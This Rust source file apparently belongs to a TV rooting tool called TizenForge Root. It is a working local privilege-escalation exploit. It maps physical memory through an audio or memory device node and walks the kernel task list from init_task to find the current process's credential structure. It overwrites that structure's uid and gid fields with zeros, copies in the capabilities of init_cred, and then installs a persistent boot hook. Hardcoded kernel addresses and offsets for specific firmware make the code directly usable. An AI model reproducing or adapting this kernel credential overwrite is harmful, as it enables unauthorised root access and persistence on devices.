//! The one-shot credential patch for the current process.

use crate::discover::{ascii_before_nul, discover_dynamic};
use crate::memory::{
    candidate_addresses, inside_ram, parse_mem_tokens, read_bootargs, read_dtb_memory,
};
use crate::node::discover_nodes;
use crate::physmem::PhysMem;
use crate::variant::{
    AddressMap, CAPS_LEN, CRED_CAPS_OFF, CRED_UID_LEN, CRED_UID_OFF, EXPECTED_CAPS, KIMG_VIRT,
    Variant, is_lowmem,
};
use crate::{
    PhysmapError, firmware_is_monitor_only, firmware_is_nkl, firmware_supported,
    read_prd_info_value,
};
use std::fs;

/// Escalates the current process to uid 0 and installs the boot hook of the default TizenForge Root paths.
pub fn root_current_process() -> Result<String, PhysmapError> {
    root_current_process_for(&tizenforge_root_bootstrap::Paths::default_tv())
}

/// Escalates the current process to uid 0 and installs the boot hook with `paths`.
///
/// The function maps physical pages through a device node, finds the kernel task list, and writes the root
/// credentials into the credential object of the current process. It writes kernel memory only after all checks
/// pass, and it reads the written values back.
pub fn root_current_process_for(
    paths: &tizenforge_root_bootstrap::Paths,
) -> Result<String, PhysmapError> {
    let mut report: Vec<String> = Vec::new();
    let my_uid = unsafe { libc::getuid() };
    let my_gid = unsafe { libc::getgid() };
    let my_euid = unsafe { libc::geteuid() };
    let my_egid = unsafe { libc::getegid() };
    let my_pid = unsafe { libc::getpid() } as u32;
    let my_comm = read_self_comm();
    report.push(format!("physmap uid={my_uid} gid={my_gid} euid={my_euid} egid={my_egid} pid={my_pid} comm={my_comm}"));

    let firmware = read_prd_info_value("Version");
    report.push(read_firmware_details());
    let kernel_version = read_kernel_version();
    report.push(format!("KERNEL={kernel_version}"));
    if !firmware.is_empty() && !firmware_supported(&firmware) {
        return Err(finish_fail(report, "UNSUPPORTED-FIRMWARE", &firmware));
    }

    let boot = read_bootargs();
    let (ranges, have_mem) = match parse_mem_tokens(&boot) {
        Some((ranges, _first)) => (ranges, true),
        None => match read_dtb_memory() {
            Some((ranges, _first)) => (ranges, true),
            None => (Vec::new(), false),
        },
    };
    let mem_diag = ranges
        .iter()
        .map(|range| format!("0x{:08x}-0x{:08x}", range.start, range.end))
        .collect::<Vec<_>>()
        .join(",");
    let mem_text = if have_mem {
        if mem_diag.is_empty() {
            "true".to_string()
        } else {
            mem_diag
        }
    } else {
        "none".to_string()
    };
    report.push(format!(
        "MEM={mem_text} boot={}",
        truncate_chars(&boot, 160)
    ));

    let candidates = candidate_addresses(&ranges, have_mem);
    let discovered = discover_nodes(&ranges, have_mem, &candidates);
    report.push(discovered.node_diag.clone());
    if discovered.alsa_tries > 1 {
        report.push(format!("alsaTries={}", discovered.alsa_tries));
    }
    if discovered.sdp_hit {
        report.push("SDP_MEM=hit".to_string());
    }
    let Some(found) = discovered.found else {
        if !discovered.alsa_note.is_empty() {
            report.push(format!("map={}", discovered.alsa_note));
        } else if !discovered.sdp_note.is_empty() {
            report.push(format!("map={}", discovered.sdp_note));
        }
        return Err(finish_fail(report, "NO-KERNEL-BASE", ""));
    };

    let mut variant = found.variant;
    let base_phys = found.base_phys;
    let delta = KIMG_VIRT.wrapping_sub(base_phys);
    let monitor_only = variant.name == "PTML-1740.0" && firmware_is_monitor_only(&firmware);
    if variant.name == "PTML-1740.0" && !monitor_only {
        variant.name = "PTML-1722.0+1740consts";
    }
    let map_mode = discovered.map_choice.clone();
    let node_name = found
        .path
        .rsplit('/')
        .next()
        .unwrap_or(&found.path)
        .to_string();
    report.push(format!(
        "node={node_name} img={} base=0x{base_phys:08x} mode={} delta=0x{delta:08x}",
        variant.name, map_mode.name
    ));
    if discovered.is_alsa {
        let map_diag = if !discovered.alsa_note.is_empty() {
            discovered.alsa_note.clone()
        } else {
            discovered.sdp_note.clone()
        };
        if !map_diag.is_empty() {
            report.push(format!("map={map_diag}"));
            if map_diag.contains("one page only") {
                report.push(
                    "map=one page only - the node refuses the page the walk needs".to_string(),
                );
            }
        }
    }
    if discovered.is_alsa && map_mode.prot == 1 {
        return Err(finish_fail(
            report,
            "NO-WRITE",
            "alsa read-only mapping only",
        ));
    }

    let mut mem = PhysMem::new(found.fd, map_mode);
    let mut address_map = AddressMap::new();

    macro_rules! try_mem {
        ($expr:expr) => {
            match $expr {
                Ok(value) => value,
                Err(error) => {
                    report.push(format!("RESULT ERROR {error}"));
                    return Err(PhysmapError::new(
                        format!("ERROR {error}"),
                        report.join("\n"),
                    ));
                }
            }
        };
    }

    if variant.dynamic {
        match discover_dynamic(&mut mem, base_phys, delta) {
            Ok(layout) => {
                variant = Variant {
                    name: "DYN-1722.0",
                    s0: variant.s0,
                    s1: variant.s1,
                    s2: variant.s2,
                    s3: variant.s3,
                    init_task: layout.init_task,
                    init_cred: layout.init_cred,
                    uep: 0,
                    dynamic: false,
                    tasks_off: layout.tasks_off,
                    pid_off: layout.pid_off,
                    modprobe: layout.modprobe,
                    real_cred_off: layout.real_cred_off,
                    cred_off: layout.cred_off,
                    comm_off: layout.comm_off,
                    flag_va: 0,
                    va2pa_va: 0,
                };
                address_map.modprobe_va = layout.modprobe;
                report.push(format!("DYN {}", layout.diag));
            }
            Err(diag) => return Err(finish_fail(report, "NO-WRITE", &diag)),
        }
    }
    if variant.modprobe != 0 {
        address_map.modprobe_va = variant.modprobe;
    }
    if variant.flag_va == 0 && firmware_is_nkl(&firmware) && kernel_version.contains("5.4.77") {
        variant.flag_va = 0xC08A_6EDC;
        variant.va2pa_va = 0xC08C_5224;
    }
    if variant.flag_va != 0 && variant.va2pa_va != 0 {
        address_map.init_sparsemem(&mut mem, delta, variant.flag_va, variant.va2pa_va);
    }
    if address_map.entries() == 0 {
        let (found_table, auto_diag) =
            address_map.init_sparsemem_auto(&mut mem, base_phys, delta, variant.init_task);
        if found_table {
            report.push(auto_diag);
        }
    }

    let init_phys = address_map.phys(variant.init_task, delta);
    if !inside_ram(&ranges, have_mem, init_phys, 0x400) {
        return Err(finish_fail(
            report,
            "NO-WRITE",
            "init_task outside declared RAM",
        ));
    }
    let init_comm = read_comm(
        &mut mem,
        init_phys.wrapping_add(variant.comm_off),
        &mut report,
    )?;
    let init_pid = try_mem!(mem.read32(init_phys.wrapping_add(variant.pid_off)));
    let uep_text = if variant.uep != 0 {
        let value = try_mem!(mem.read32(address_map.phys(variant.uep, delta)));
        format!("0x{value:08x}")
    } else {
        "na".to_string()
    };
    report.push(format!(
        "init_task comm={init_comm} pid={init_pid} uep={uep_text}"
    ));
    if init_pid != 0 || !init_comm.starts_with("swapper") {
        return Err(finish_fail(report, "NO-WRITE", "init_task sanity failed"));
    }

    let head_virt = variant.init_task.wrapping_add(variant.tasks_off);
    let sig15c = try_mem!(mem.read32(init_phys.wrapping_add(0x15c)));
    let t_next = try_mem!(mem.read32(init_phys.wrapping_add(variant.tasks_off)));
    let t_prev = try_mem!(mem.read32(init_phys.wrapping_add(variant.tasks_off).wrapping_add(4)));
    let next_low = is_lowmem(t_next) && (t_next & 3) == 0;
    let prev_low = is_lowmem(t_prev) && (t_prev & 3) == 0;
    let read_check = sig15c == 0xC096_05C0 && init_comm == "swapper/0" && next_low && prev_low;
    let mut next_phys_text = "na".to_string();
    let mut hop_phys_text = "na".to_string();
    let mut hop_idx = 0u32;
    let mut hop_base = 0u32;
    if next_low {
        let next_virt = t_next.wrapping_sub(variant.tasks_off);
        let next_phys = address_map.phys(next_virt, delta);
        next_phys_text = format!("0x{next_phys:08x}");
        hop_phys_text = format!("0x{:08x}", address_map.phys(t_next, delta));
        hop_idx = (next_virt.wrapping_sub(crate::variant::PAGE_OFFSET)) >> 22;
        hop_base = address_map.entry(hop_idx as usize);
    }
    report.push(format!(
        "SPARSE={} flag=0x{:08x} E={} hopIdx={} hopBase=0x{:08x}",
        address_map.mode(),
        address_map.flag(),
        address_map.entries(),
        hop_idx,
        hop_base
    ));
    report.push(format!(
        "readcheck={} nextPhys={} hopPhys={}",
        if read_check { "OK" } else { "FAIL" },
        next_phys_text,
        hop_phys_text
    ));

    if !next_low {
        return Err(finish_fail(report, "NO-WRITE", "tasks.next not lowmem"));
    }

    let mut cred_virt = 0u32;
    let mut real_cred_virt = 0u32;
    let mut task_comm = String::new();
    let mut found_task = false;
    let mut walk_err = String::new();
    let mut guard = 0u32;
    let mut found_pid = 0u32;
    let mut hop_info = String::new();
    let mut node_virt = t_next;
    while node_virt != head_virt && guard < 8192 {
        guard += 1;
        if !is_lowmem(node_virt) || (node_virt & 3) != 0 {
            walk_err = format!("bad list ptr 0x{node_virt:08x}");
            break;
        }
        let task_virt = node_virt.wrapping_sub(variant.tasks_off);
        if !is_lowmem(task_virt) {
            walk_err = format!("bad task va 0x{task_virt:08x}");
            break;
        }
        let task_phys = address_map.phys(task_virt, delta);
        if !inside_ram(&ranges, have_mem, task_phys, 0x400) {
            walk_err = format!("task outside RAM 0x{task_phys:08x}");
            break;
        }
        let comm_bytes = try_mem!(mem.read_bytes(task_phys.wrapping_add(variant.comm_off), 16));
        let comm = ascii_before_nul(&comm_bytes);
        if guard == 1 {
            hop_info = format!(
                "hop0=0x{node_virt:08x} pa=0x{:08x} tphys=0x{task_phys:08x} commhex={}",
                address_map.phys(node_virt, delta),
                hex(&comm_bytes)
            );
        }
        if comm == my_comm {
            let candidate_cred = try_mem!(mem.read32(task_phys.wrapping_add(variant.cred_off)));
            let candidate_real =
                try_mem!(mem.read32(task_phys.wrapping_add(variant.real_cred_off)));
            if is_lowmem(candidate_cred) && candidate_cred == candidate_real {
                let cred_phys = address_map.phys(candidate_cred, delta);
                if inside_ram(&ranges, have_mem, cred_phys, 0x30) {
                    let uid = try_mem!(mem.read32(cred_phys.wrapping_add(4)));
                    let gid = try_mem!(mem.read32(cred_phys.wrapping_add(8)));
                    let euid = try_mem!(mem.read32(cred_phys.wrapping_add(0x14)));
                    let egid = try_mem!(mem.read32(cred_phys.wrapping_add(0x18)));
                    if uid == my_uid && gid == my_gid && euid == my_euid && egid == my_egid {
                        task_comm = comm;
                        cred_virt = candidate_cred;
                        real_cred_virt = candidate_real;
                        found_task = true;
                        found_pid = try_mem!(mem.read32(task_phys.wrapping_add(variant.pid_off)));
                        walk_err.clear();
                        break;
                    }
                    walk_err = format!("cred mismatch u={uid},g={gid},eu={euid},eg={egid}");
                } else {
                    walk_err = format!("cred outside RAM cv=0x{candidate_cred:08x}");
                }
            } else {
                walk_err = format!(
                    "cred ptr invalid cv=0x{candidate_cred:08x} rcv=0x{candidate_real:08x}"
                );
            }
        }
        let next_phys = address_map.phys(node_virt, delta);
        if !inside_ram(&ranges, have_mem, next_phys, 4) {
            walk_err = format!("next outside RAM 0x{next_phys:08x}");
            break;
        }
        let next = try_mem!(mem.read32(next_phys));
        if next == node_virt {
            walk_err = format!("self-loop at 0x{node_virt:08x}");
            break;
        }
        node_virt = next;
    }
    if found_task {
        report.push(format!(
            "taskOff=0x{:x} comm={} pid={}",
            variant.tasks_off, task_comm, found_pid
        ));
    } else if walk_err.is_empty() {
        walk_err = format!("no comm+cred match walked={guard}");
    }
    if !found_task {
        let mut anchor = t_prev;
        let mut back = 0u32;
        let mut back_diag = String::new();
        if variant.pid_off == 0 {
            back_diag.push_str(" skip(pidoff0)");
        }
        while variant.pid_off != 0 && back < 64 && anchor != 0 {
            back += 1;
            if !is_lowmem(anchor) || (anchor & 3) != 0 {
                back_diag.push_str(&format!(" badptr=0x{anchor:08x}"));
                break;
            }
            let task_virt = anchor.wrapping_sub(variant.tasks_off);
            if !is_lowmem(task_virt) {
                back_diag.push_str(&format!(" badtaskva{back}=0x{task_virt:08x}"));
                break;
            }
            let task_phys = address_map.phys(task_virt, delta);
            if !inside_ram(&ranges, have_mem, task_phys, variant.comm_off + 16) {
                back_diag.push_str(&format!(" oob{back}=0x{task_phys:08x}"));
                break;
            }
            let comm_bytes = match mem.read_bytes(task_phys.wrapping_add(variant.comm_off), 16) {
                Ok(bytes) => bytes,
                Err(_) => {
                    back_diag.push_str(&format!(" err{back}"));
                    break;
                }
            };
            let comm = ascii_before_nul(&comm_bytes);
            if comm.is_empty() {
                back_diag.push_str(&format!(" zeropage{back}=0x{task_phys:08x}"));
                break;
            }
            if comm == my_comm {
                let values = (
                    mem.read32(task_phys.wrapping_add(variant.pid_off)),
                    mem.read32(task_phys.wrapping_add(variant.cred_off)),
                    mem.read32(task_phys.wrapping_add(variant.real_cred_off)),
                );
                if let (Ok(pid), Ok(cred), Ok(real_cred)) = values {
                    if pid == my_pid && is_lowmem(cred) && cred == real_cred {
                        let cred_phys = address_map.phys(cred, delta);
                        if inside_ram(&ranges, have_mem, cred_phys, 0x30) {
                            let ids = (
                                mem.read32(cred_phys.wrapping_add(4)),
                                mem.read32(cred_phys.wrapping_add(8)),
                                mem.read32(cred_phys.wrapping_add(0x14)),
                                mem.read32(cred_phys.wrapping_add(0x18)),
                            );
                            if let (Ok(uid), Ok(gid), Ok(euid), Ok(egid)) = ids {
                                if uid == my_uid
                                    && gid == my_gid
                                    && euid == my_euid
                                    && egid == my_egid
                                {
                                    cred_virt = cred;
                                    real_cred_virt = real_cred;
                                    found_task = true;
                                    walk_err.clear();
                                    report.push(format!(
                                        "selfanchor=hit hop={back} task=0x{task_virt:08x} phys=0x{task_phys:08x} cred=0x{cred:08x} credPhys=0x{cred_phys:08x}"
                                    ));
                                    break;
                                }
                                back_diag.push_str(&format!(" selfcred={uid}/{gid}"));
                            } else {
                                back_diag.push_str(" selfread=mem");
                            }
                        } else {
                            back_diag.push_str(&format!(" selfcred-oob=0x{cred_phys:08x}"));
                        }
                    } else {
                        back_diag.push_str(&format!(" selfpid={pid} cred=0x{cred:08x}"));
                    }
                } else {
                    back_diag.push_str(" selfread=mem");
                }
            }
            let previous =
                match mem.read32(task_phys.wrapping_add(variant.tasks_off).wrapping_add(4)) {
                    Ok(pointer) => pointer,
                    Err(_) => break,
                };
            if previous == anchor {
                break;
            }
            anchor = previous;
        }
        if !found_task {
            report.push(format!("selfanchor=miss{back_diag}"));
        }
    }
    if !found_task {
        report.push(format!("walk {walk_err} {hop_info}"));
        let message = if walk_err.is_empty() {
            format!("task not found (walked={guard})")
        } else {
            format!("task not found ({walk_err})")
        };
        return Err(finish_fail(report, "NO-WRITE", &message));
    }

    if !is_lowmem(cred_virt) || cred_virt != real_cred_virt {
        return Err(finish_fail(report, "NO-WRITE", "cred pointer check failed"));
    }
    let cred_phys = address_map.phys(cred_virt, delta);
    let cred_uid = try_mem!(mem.read32(cred_phys.wrapping_add(4)));
    let cred_gid = try_mem!(mem.read32(cred_phys.wrapping_add(8)));
    let cred_euid = try_mem!(mem.read32(cred_phys.wrapping_add(0x14)));
    let cred_egid = try_mem!(mem.read32(cred_phys.wrapping_add(0x18)));
    if cred_uid != my_uid || cred_gid != my_gid || cred_euid != my_euid || cred_egid != my_egid {
        return Err(finish_fail(report, "NO-WRITE", "cred sanity failed"));
    }
    let init_cred_phys = address_map.phys(variant.init_cred, delta);
    let init_uid = try_mem!(mem.read32(init_cred_phys.wrapping_add(4)));
    let init_gid = try_mem!(mem.read32(init_cred_phys.wrapping_add(8)));
    let caps = try_mem!(mem.read_bytes(init_cred_phys.wrapping_add(CRED_CAPS_OFF), CAPS_LEN));
    if init_uid != 0 || init_gid != 0 || caps[..] != EXPECTED_CAPS[..] {
        return Err(finish_fail(report, "NO-WRITE", "init_cred sanity failed"));
    }

    let zeros = [0u8; CRED_UID_LEN];
    try_mem!(mem.write_bytes(cred_phys.wrapping_add(CRED_UID_OFF), &zeros));
    try_mem!(mem.write_bytes(cred_phys.wrapping_add(CRED_CAPS_OFF), &caps));
    let a_uid = try_mem!(mem.read32(cred_phys.wrapping_add(4)));
    let a_gid = try_mem!(mem.read32(cred_phys.wrapping_add(8)));
    let a_suid = try_mem!(mem.read32(cred_phys.wrapping_add(0xc)));
    let a_sgid = try_mem!(mem.read32(cred_phys.wrapping_add(0x10)));
    let a_euid = try_mem!(mem.read32(cred_phys.wrapping_add(0x14)));
    let a_egid = try_mem!(mem.read32(cred_phys.wrapping_add(0x18)));
    let a_fsgid = try_mem!(mem.read32(cred_phys.wrapping_add(0x20)));
    let caps_after = try_mem!(mem.read_bytes(cred_phys.wrapping_add(CRED_CAPS_OFF), CAPS_LEN));
    let now_uid = unsafe { libc::getuid() };
    let now_euid = unsafe { libc::geteuid() };
    let now_gid = unsafe { libc::getgid() };
    let now_egid = unsafe { libc::getegid() };
    let ok = a_uid == 0
        && a_gid == 0
        && a_suid == 0
        && a_sgid == 0
        && a_euid == 0
        && a_egid == 0
        && a_fsgid == 0
        && caps_after == caps
        && now_uid == 0
        && now_euid == 0
        && now_gid == 0
        && now_egid == 0;
    report.push(format!(
        "ROOT={} getuid={} geteuid={} getgid={} getegid={}",
        if ok { "YES" } else { "NO" },
        now_uid,
        now_euid,
        now_gid,
        now_egid
    ));
    if !ok {
        return Err(finish_fail(report, "NO-WRITE", "root verification failed"));
    }
    report.push("ROOT_SOURCE=ONESHOT".to_string());
    report.push("UEP=SKIP (one-shot root; not disarmed)".to_string());
    if monitor_only {
        report.push("MONITOR_ROOT=YES (persistence install skipped)".to_string());
        report.push("BOOT_HOOK=skipped (monitor-only firmware)".to_string());
        return Ok(report.join("\n"));
    }
    let hook = tizenforge_root_bootstrap::install_hook_if_present(paths);
    report.push(match &hook {
        Ok(true) => "BOOT_HOOK=installed".to_string(),
        Ok(false) => "BOOT_HOOK=skipped (root package is not installed)".to_string(),
        Err(error) => format!("BOOT_HOOK=failed: {error}"),
    });
    match hook {
        Ok(_) => Ok(report.join("\n")),
        Err(error) => Err(finish_fail(report, "BOOT-HOOK-FAILED", &error)),
    }
}

fn finish_fail(report: Vec<String>, kind: &str, message: &str) -> PhysmapError {
    let mut report = report;
    let line = if message.is_empty() {
        kind.to_string()
    } else {
        format!("{kind} {message}")
    };
    report.push(format!("RESULT {line}"));
    PhysmapError::new(line, report.join("\n"))
}

fn read_comm(
    mem: &mut PhysMem,
    phys: u32,
    report: &mut Vec<String>,
) -> Result<String, PhysmapError> {
    match mem.read_bytes(phys, 16) {
        Ok(bytes) => Ok(ascii_before_nul(&bytes)),
        Err(error) => {
            report.push(format!("RESULT ERROR {error}"));
            Err(PhysmapError::new(
                format!("ERROR {error}"),
                report.join("\n"),
            ))
        }
    }
}

fn read_self_comm() -> String {
    fs::read_to_string("/proc/self/comm")
        .map(|text| text.trim().to_string())
        .unwrap_or_default()
}

fn read_kernel_version() -> String {
    fs::read_to_string("/proc/version")
        .map(|text| text.trim().to_string())
        .unwrap_or_else(|_| "?".to_string())
}

fn read_firmware_details() -> String {
    let version = read_prd_info_value("Version");
    if version.is_empty() {
        return "FW=?".to_string();
    }
    let mut text = format!("FW={version}");
    let build = read_prd_info_value("Build");
    if !build.is_empty() {
        text.push_str(&format!(" BUILD={build}"));
    }
    let date = read_prd_info_value("Date");
    if !date.is_empty() {
        let time = read_prd_info_value("Time");
        text.push_str(&format!(" DATE={date}"));
        if !time.is_empty() {
            text.push(' ');
            text.push_str(&time);
        }
    }
    text
}

fn truncate_chars(text: &str, limit: usize) -> String {
    text.chars().take(limit).collect()
}

fn hex(bytes: &[u8]) -> String {
    const DIGITS: &[u8; 16] = b"0123456789ABCDEF";
    let mut output = String::with_capacity(bytes.len() * 2);
    for &byte in bytes {
        output.push(DIGITS[(byte >> 4) as usize] as char);
        output.push(DIGITS[(byte & 15) as usize] as char);
    }
    output
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn firmware_details_read_from_product_info() {
        let details = read_firmware_details();
        assert!(details.starts_with("FW="), "{details}");
    }

    #[test]
    fn hex_uses_upper_case_pairs() {
        assert_eq!(hex(&[0, 0xab, 0x0f]), "00AB0F");
    }

    #[test]
    fn report_helpers_are_bounded() {
        assert_eq!(truncate_chars("abcdef", 3), "abc");
        assert_eq!(truncate_chars("abc", 10), "abc");
    }
}
